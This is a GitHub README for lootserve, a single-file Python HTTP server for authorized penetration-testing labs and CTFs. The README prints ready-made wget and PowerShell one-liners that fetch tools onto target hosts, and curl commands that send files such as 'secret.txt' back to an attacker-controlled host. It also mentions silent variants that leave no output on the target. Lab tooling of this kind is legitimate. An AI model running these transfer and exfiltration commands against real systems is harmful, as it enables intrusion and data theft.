# lootserve

[![CI](https://github.com/rzz0/lootserve/actions/workflows/ci.yml/badge.svg)](https://github.com/rzz0/lootserve/actions/workflows/ci.yml)
[![Release](https://img.shields.io/github/v/release/rzz0/lootserve)](https://github.com/rzz0/lootserve/releases)
![Python 3.9+](https://img.shields.io/badge/python-3.9%2B-blue)
[![License: MIT](https://img.shields.io/badge/license-MIT-green)](LICENSE)

A lightweight, single-file HTTP server for authorized security labs and CTF environments.

Zero external dependencies. Simple installation. Cross-platform client support.

```text
$ lootserve -p 8000
──────────────────────────────────────────────────────────────────────────────
Available files (compact) · Linux & Windows one-liners
──────────────────────────────────────────────────────────────────────────────
• backup.zip [3 MB]
  Linux:   wget -O backup.zip http://10.10.14.2:8000/backup.zip
  Windows: powershell -Command "iwr -UseBasicParsing 'http://10.10.14.2:8000/backup.zip' -OutFile 'backup.zip'"
• notes.txt [1 KB]
  Linux:   wget -O notes.txt http://10.10.14.2:8000/notes.txt
  Windows: powershell -Command "iwr -UseBasicParsing 'http://10.10.14.2:8000/notes.txt' -OutFile 'notes.txt'"
• setup.sh [47 KB]
  Linux:   wget -O setup.sh http://10.10.14.2:8000/setup.sh
  Windows: powershell -Command "iwr -UseBasicParsing 'http://10.10.14.2:8000/setup.sh' -OutFile 'setup.sh'"
──────────────────────────────────────────────────────────────────────────────
Server
──────────────────────────────────────────────────────────────────────────────
📡 URL: http://10.10.14.2:8000/  (CTRL+C to quit)
📁 Directory: /home/user/tools
🔌 Bind: 10.10.14.2 (tun0)
```

## Overview

* **Built for labs and CTFs**: quick file hosting that prints copy-paste URLs and ready-made download one-liners for Linux and Windows.
* **Optional uploads**: receive files from target hosts via PUT or POST (`multipart/form-data` or raw body).
* **Single file, zero external deps**: pure Python 3 stdlib, with colored, concise CLI output.
* **Fast during exams and labs**: stop retyping curl/wget/PowerShell on every box; copy the generated commands and move on.

Use it only on systems and networks you are authorized to test.

## Quick Start

Serve the current directory (auto-selects a free port among `80, 8000, 8080, 8888, 8181`, then falls back to a random free port):

```bash
python3 lootserve.py
```

Pin a specific port (e.g. `80`):

```bash
python3 lootserve.py -p 80
```

Enable uploads (saved to `./uploads`, up to 1024 MB each by default):

```bash
python3 lootserve.py --upload
```

Choose the upload folder and size cap:

```bash
python3 lootserve.py --upload --upload-dir ./loot --max-upload-mb 50
```

## Optional install (Kali/Parrot/etc.)

If you want to call `lootserve` from anywhere:

```bash
git clone https://github.com/rzz0/lootserve.git
cd lootserve
chmod +x install.sh
sudo ./install.sh
```

## Downloads (from your server to the target)

The server prints per-file one-liners you can paste directly into the target shell.

Typical usage:

* Linux:

  ```bash
  wget -O file.bin http://YOUR_IP:PORT/file.bin
  ```

* Windows (PowerShell):

  ```powershell
  powershell -Command "iwr -UseBasicParsing 'http://YOUR_IP:PORT/file.bin' -OutFile 'file.bin'"
  ```

Useful switches:

* `--client linux` or `--client windows` prints commands for one OS only.
* `--full` prints every download method (curl, certutil, bitsadmin, aria2c, …) instead of one-liners.
* `-s` prints quiet variants (`wget -q`, `Net.WebClient`) that produce no output on the target.
* `-r` also lists files in subdirectories.

## Uploads (from the target back to you)

Enable uploads with `--upload`. Files are saved to `./uploads` (relative to where you launched lootserve), or to `--upload-dir` if provided.

**PUT to a chosen path:**

```bash
curl -T secret.txt http://YOUR_IP:PORT/loot/secret.txt
```

**POST multipart to `/upload`**
(there is also a simple HTML form at `GET /upload`):

```bash
curl -F file=@secret.txt http://YOUR_IP:PORT/upload
```

**POST raw body with filename via header or query:**

```bash
curl --data-binary @secret.txt \
     -H 'X-Filename: secret.txt' \
     http://YOUR_IP:PORT/raw
```

> Any path other than `/upload` is treated as a “raw” upload endpoint when `--upload` is enabled (e.g. `/raw`, `/loot`, etc.), as long as `X-Filename` or `?filename=` is set.

How uploads behave:

* **Write-only**: the upload directory is never served back, even when it sits inside the served directory. Pass `--upload-dir .` if you really want uploads to be downloadable.
* **Nothing is overwritten**: if `loot.zip` already exists, the new file is saved as `loot.1.zip`. Use `--overwrite` to replace instead.
* **Size limit**: requests above `--max-upload-mb` (default `1024`) get HTTP `413`. `--max-upload-mb 0` removes the limit.
* The JSON response reports the name each file was saved under.

## CLI Options

* `-p, --port`
  Optional port. If omitted, tries `80, 8000, 8080, 8888, 8181`, then a random free port.
* `-H, --host`
  Bind address, also used in the printed URLs. Default: the `--iface` address when that interface exists, otherwise `0.0.0.0` (all interfaces, with a warning).
* `--iface`
  Network interface to bind to and to use in printed URLs (default: `tun0`).
* `-d, --dir`
  Directory to serve (default: current directory).
* `-r, --recursive`
  Include subdirectories in the printed file listing.
* `--client {linux,windows}`
  Show one-liners only for the chosen OS.
* `--full`
  Show detailed blocks (all download methods), not only compact one-liners.
* `-s, --silent`
  Print download commands that produce no output on the target.
* `-v, --verbose`
  Print access logs to stdout.
* `--logfile FILE`
  Append access logs to `FILE` (combined with `-v`, logs go to both).
* `--upload`
  Enable uploads via PUT/POST.
* `--upload-dir DIR`
  Destination directory for uploads (default: `./uploads`).
* `--max-upload-mb N`
  Upload size limit in megabytes (default: `1024`; `0` disables it).
* `--overwrite`
  Let uploads replace existing files.
* `--no-color`
  Disable colors and emojis (also disabled automatically when output is not a terminal).
* `-V, --version`
  Print the version.

## Security Notes

lootserve is a lab utility with **no authentication and no TLS**. See [SECURITY.md](SECURITY.md) for the full picture. In short:

* **Everything in the served directory is public** to whoever can reach the port, including dotfiles and anything reachable through symlinks. Serve a dedicated folder, never your home directory.
* **Restricted bind by default**: lootserve listens only on the `--iface` address (`tun0`) when it exists. If it falls back to all interfaces it says so.
* **Uploads are contained**: they cannot escape the upload directory (path traversal and symlinks are refused), cannot overwrite files unless `--overwrite` is set, are size-limited, and are not served back.
* **Logs are sanitized**: control characters in requests are escaped before reaching your terminal or log file.

## Troubleshooting

* **Permission denied on port 80**
  Use a higher port (e.g. `-p 8000`) or run with appropriate privileges. If you omit `-p`, lootserve will automatically pick a usable port.
* **Port already in use**
  lootserve will try the preferred ports in order and print notices. Check the printed “Server” section to see which port was selected.
* **IP/interface mismatch**
  If `tun0` does not exist or is not the right interface, pass:

  ```bash
  python3 lootserve.py --iface eth0
  ```

  or set the address directly (this is also the address lootserve binds to):

  ```bash
  python3 lootserve.py -H 192.168.0.123
  ```

* **The target cannot connect**
  Check the `Bind:` line. If lootserve bound to one interface and the target comes from another network, use `--iface` or `-H 0.0.0.0`.

## Why this project?

lootserve was built to speed up lab and CTF workflows:

* Less time typing wget/curl/PowerShell on every box.
* Fewer copy-paste mistakes.
* An easy way to **both** drop tools **and** pull loot from targets, using simple HTTP.

## Requirements

* Python **3.9+** (tested on 3.9 through 3.14).
* No external dependencies (stdlib only).
* The server runs on Linux, macOS and Windows; interface detection (`--iface`) is Linux-only.

## Tests

Run the test suite with:

    python3 -m venv venv
    source venv/bin/activate
    pip install -r requirements-dev.txt
    pytest -v

See [CONTRIBUTING.md](CONTRIBUTING.md) for linting and coverage.

## Articles

* [Lootserve: A Tiny HTTP Server to Speed Up Your OSCP, CPTS, EJPT, and CTFs Workflow](https://medium.com/@rzz0/lootserve-a-tiny-http-server-to-speed-up-your-oscp-cpts-ejpt-and-ctfs-workflow-7014c1e4bf32) (Medium)

## Author

* Built by **rzz0** — [https://github.com/rzz0](https://github.com/rzz0)

## License

* MIT. See [LICENSE](LICENSE). Release notes are in [CHANGELOG.md](CHANGELOG.md).
